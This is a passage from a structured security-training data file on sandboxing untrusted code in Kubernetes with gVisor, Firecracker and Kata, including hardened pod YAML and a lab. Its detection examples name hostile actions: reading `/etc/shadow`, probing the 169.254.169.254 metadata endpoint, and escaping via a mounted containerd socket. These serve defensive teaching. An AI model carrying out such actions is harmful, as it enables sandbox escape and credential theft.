          "Trusted internal microservices stay on `runc` for native speed, while LLM code-runner pods carry `runtimeClassName: gvisor` (or `kata-fc`) so a kernel LPE inside the runner cannot touch co-tenant pods.",
      },
      {
        title: "gVisor Architecture: Sentry, Gofer & Host Syscall Reduction",
        explanation:
          "gVisor implements the Linux ABI inside a memory-safe Go user-space process (Sentry) that handles ~250+ Linux syscalls itself while its host seccomp filter permits only roughly 50-70 tightly scoped host syscalls (with ~20 on the common hot path, versus 300+ in default `runc`). File operations proxy out-of-band through an isolated Gofer process.",
        keyMechanism:
          "KVM or `systrap` platforms intercept guest syscalls and dispatch them to Sentry instead of the host Linux kernel.",
        example:
          "When untrusted Python calls `openat()` and `socket()`, Sentry handles the syscall in Go user space and proxies allowed file I/O through `runsc-gofer`, exposing only ~50-70 filtered host syscalls instead of 300+.",
      },
      {
        title: "Firecracker & Kata MicroVMs: Hardware KVM Isolation",
        explanation:
          "Firecracker (written in Rust) and Kata Containers boot each pod inside an ultra-lightweight KVM virtual machine (~125ms boot, minimal RAM overhead) with its own guest Linux kernel and no legacy QEMU PCI/BIOS device surface.",
        keyMechanism:
          "Intel VT-x / AMD-V hardware virtualization enforces EPT/NPT guest memory isolation, backed by a jailed single-purpose VMM process.",
        example:
          "Kata with Firecracker boots a dedicated Linux guest kernel per pod in ~125ms with ~5 MiB VMM overhead, isolating guest memory via hardware EPT/NPT without legacy QEMU PCI/USB emulators.",
      },
      {
        title: "Combining MicroVMs with Egress Proxies & Resource Quotas",
        explanation:
          "Even inside a microVM or gVisor sandbox, untrusted workloads can still abuse network egress (SSRF, C2, lateral probes) or exhaust host CPU/disk I/O unless paired with default-deny NetworkPolicies, egress proxies, and strict cgroup limits.",
        keyMechanism:
          "VMM jailer wraps each microVM process in chroot, seccomp, non-root UID, and cgroup CPU/memory caps.",
        example:
          "Wrapping each microVM in Firecracker's `jailer` (`chroot` + `seccomp` + UID `65532`) plus an egress Envoy allowlist prevents a rogue script from mining CPU or exfiltrating via raw TCP.",
      },
    ],
    practicalExample: {
      title: "Routing Untrusted Multi-Tenant Sandbox Pods to gVisor / Kata RuntimeClass",
      scenario:
        "A platform executes untrusted user scripts or LLM-generated Python code inside Kubernetes. Running those pods on the default runc runtime exposes the shared host Linux kernel to local kernel exploits.",
      vulnerableOrAttack: {
        language: "yaml",
        filename: "shared-kernel-sandbox.yaml",
        code: `apiVersion: v1
kind: Pod
metadata:
  name: untrusted-code-runner
  namespace: ai-sandbox
spec:
  # Defaults to runc: shares host Linux kernel across all tenants on the node!
  containers:
    - name: runner
      image: ghcr.io/corp/python-sandbox@sha256:11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff
      command: ["python3", "/work/user_script.py"]`,
        annotation:
          "Without a RuntimeClass, user_script.py executes directly against the shared host Linux kernel; any kernel zero-day compromises all co-located workloads.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "isolated-runtimeclass-sandbox.yaml",
        code: `apiVersion: node.k8s.io/v1
kind: RuntimeClass
metadata:
  name: gvisor
handler: runsc
scheduling:
  nodeSelector:
    sandbox-runtime: gvisor
---
apiVersion: v1
kind: Pod
metadata:
  name: untrusted-code-runner
  namespace: ai-sandbox
spec:
  runtimeClassName: gvisor # Or kata-fc on bare-metal KVM nodes
  automountServiceAccountToken: false
  securityContext:
    runAsNonRoot: true
    runAsUser: 65532
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: runner
      image: ghcr.io/corp/python-sandbox@sha256:11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
      resources:
        limits:
          cpu: "500m"
          memory: "512Mi"
          ephemeral-storage: "256Mi"`,
        annotation:
          "Routes untrusted execution through the gVisor (`runsc`) user-space kernel onto dedicated `sandbox-runtime: gvisor` nodes (or `kata-fc` on KVM nodes), with Restricted PSA `seccompProfile`, zero ServiceAccount token, and bounded CPU/memory/storage.",
      },
      walkthrough: [
        "Install `runsc` (gVisor) or Kata Containers with Firecracker/Cloud Hypervisor on dedicated untrusted-workload node pools and register a Kubernetes `RuntimeClass` with a matching `scheduling.nodeSelector`.",
        "Assign `runtimeClassName: gvisor` (or `kata-fc`) to all untrusted code-execution, document-parser, and AI-agent sandbox pods via Admission Policy.",
        "Disable ServiceAccount token mounting, enforce `readOnlyRootFilesystem` and `seccompProfile: RuntimeDefault`, and bind strict CPU, memory, and `ephemeral-storage` limits.",
        "Pair the sandbox with a strict egress proxy/`NetworkPolicy` so isolated workloads cannot probe internal cloud metadata or private subnets.",
      ],
    },
    caveats: [
      {
        title: "gVisor Adds Noticeable Syscall and Filesystem I/O Overhead",
        detail:
          "Intercepting high-frequency syscalls and proxying disk writes through Gofer degrades database, heavy build, and high-throughput I/O workloads; reserve gVisor for untrusted parsers, HTTP handlers, and code sandboxes.",
        example:
          "Running `npm install` (50,000 small file `stat`/`openat` calls) or PostgreSQL inside `runsc` slows down 3x-8x due to Gofer file-proxy round trips compared to native `runc`.",
      },
      {
        title: "Firecracker and Kata Require KVM Hardware Virtualization",
        detail:
          "Running KVM microVMs in cloud environments requires bare-metal instances (`.metal`) or hypervisors with nested virtualization explicitly enabled; standard virtualized cloud nodes often lack `/dev/kvm`.",
        example:
          "Scheduling a `runtimeClassName: kata-fc` pod onto a standard `m6i.xlarge` EC2 node fails with `open /dev/kvm: no such file or directory` because only `.metal` instances expose KVM.",
      },
      {
        title: "Host eBPF Runtime Sensors Cannot Directly Inspect MicroVM Guest Internals",
        detail:
          "Because Firecracker and Kata boot a separate guest Linux kernel inside KVM, host DaemonSets like Falco or Tetragon only observe the host VMM process (`firecracker`/`qemu`), not individual guest processes; pair microVMs with host egress proxy inspection and guest-side or Kata-agent telemetry.",
        example:
          "When a script spawns `/bin/sh` inside a Kata microVM, host Tetragon only sees the `firecracker` VMM process running `ioctl(KVM_RUN)` and misses the guest `execve` unless guest-side telemetry or egress inspection is enabled.",
      },
    ],
    edgeCases: [
      {
        title: "gVisor Syscall Compatibility Gaps vs. Firecracker Nested KVM Needs",
        scenario:
          "A customer workload running Docker-in-Docker, eBPF tools, or niche `ioctl` calls fails inside gVisor because Sentry does not implement every obscure Linux kernel subsystem, while Firecracker fails to boot on standard non-KVM cloud VMs.",
        mitigation:
          "Use gVisor on standard cloud VMs for general untrusted apps/parsers/Python sandboxes, and provision bare-metal KVM node pools with Kata/Firecracker for workloads needing full Linux kernel compatibility.",
        example:
          "A CI runner pod scheduled on `runtimeClassName: gvisor` crashes with `ENOSYS` when running BuildKit/eBPF tools, whereas moving it to a `.metal` `kata-fc` pool gives full Linux kernel compatibility.",
      },
      {
        title: "Host-Side Escape via Exposed VMM or virtio-fs Host Bind Mounts",
        scenario:
          "Mounting sensitive host paths via `virtio-fs` into a Kata microVM or using an overly complex QEMU device model re-introduces host-level escape paths even with separate guest kernels.",
        mitigation:
          "Use minimal Rust VMMs (Firecracker or Cloud Hypervisor), run each VMM inside the Firecracker `jailer` (`chroot` + `seccomp` + non-root), and forbid `hostPath` mounts into sandboxed pods.",
        example:
          "Mounting `hostPath: /var/run/containerd` into a Kata pod over `virtio-fs` lets guest code talk straight to the host container runtime socket and escape the microVM boundary.",
      },
      {
        title: "Microarchitectural Side Channels Across Co-Resident Sandboxes",
        scenario:
          "Even isolated KVM microVMs sharing hyperthreaded physical CPU cores can leak sensitive secrets via transient execution or L1/branch-predictor side channels.",
        mitigation:
          "Disable SMT (`nosmt`) or enable Linux Core Scheduling on sensitive multi-tenant bare-metal hosts alongside updated CPU microcode.",
        example:
          "Two untrusted tenant microVMs sharing SMT sibling threads on one physical core leak L1 cache/branch-predictor timing unless the bare-metal host boots with `nosmt` or enforces Linux Core Scheduling.",
      },
    ],
    detection: [
      {
        source: "Kubernetes Admission Controller & API Server Audit Logs",
        signal:
          "Any Pod created in untrusted/sandbox namespaces (`ai-sandbox`, `ci-runners`) missing `spec.runtimeClassName` (`gvisor` or `kata-fc`), requesting `hostPath`/`hostNetwork`, or landing on a node lacking the `sandbox-runtime` label.",
        example:
          "K8s Audit logs `verb: \"create\", namespace: \"ai-sandbox\", objectRef.resource: \"pods\"` with `requestObject.spec.runtimeClassName: null`, triggering an immediate admission rejection alert.",
      },
      {
        source: "Host Kernel auditd SECCOMP (type=1326) & Host eBPF Telemetry",
        signal:
          "Unexpected host syscalls or `SCMP_ACT_KILL` denials from `runsc-sandbox`, `runsc-gofer`, or jailed `firecracker` processes, or any VMM process attempting to open host filesystem paths outside its jailer chroot.",
        example:
          "Host auditd emits `type=SECCOMP comm=\"runsc-sandbox\" syscall=59 code=0x80000000` (`SCMP_ACT_KILL_PROCESS`) or `comm=\"firecracker\"` attempting `openat(\"/etc/shadow\")` outside `/srv/jailer`.",
      },
      {
        source: "Egress Proxy & CNI NetworkPolicy Logs (Envoy / Cilium Hubble)",
        signal:
          "Outbound connection attempts from sandboxed pods toward `169.254.169.254`, RFC 1918 private networks, the Kubernetes API server, or non-allowlisted external hosts, alongside repeated cgroup `OOMKilled` / CPU-throttling bursts indicating sandbox DoS or escape probing.",
        example:
          "Envoy egress log emits `src_pod=ai-sandbox/untrusted-code-runner dst=169.254.169.254:80 action=DENY` paired with Kubernetes event `Warning OOMKilling container=runner`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure `runsc` (gVisor) with Docker or `kind`, compare a default shared-kernel `runc` container against `--runtime=runsc` (`runtimeClassName: gvisor`), and verify both Sentry syscall isolation and Kubernetes admission enforcement.",
      tools: ["gVisor (runsc)", "Firecracker / Kata Containers", "Docker / containerd", "Kubernetes RuntimeClass"],
      verificationSteps: [
        "Run a standard `runc` container (`docker run --rm alpine uname -r`) and confirm it reports the exact host kernel version and appears directly as a child process on the host via `ps aux`.",
        "Run the same image with `--runtime=runsc`, execute `dmesg` inside the container, and verify it displays gVisor's simulated boot banner rather than the host kernel ring buffer.",
        "Inspect host `ps aux` and confirm the sandboxed workload runs inside isolated `runsc-sandbox` and `runsc-gofer` (or jailed `firecracker`) processes rather than invoking host kernel syscalls directly.",
        "Apply a test pod in the `ai-sandbox` namespace omitting `runtimeClassName` or requesting `hostPath`, and verify your Admission Policy rejects it immediately.",
      ],
    },
    relatedIds: [37, 44, 68, 119],
  },
];
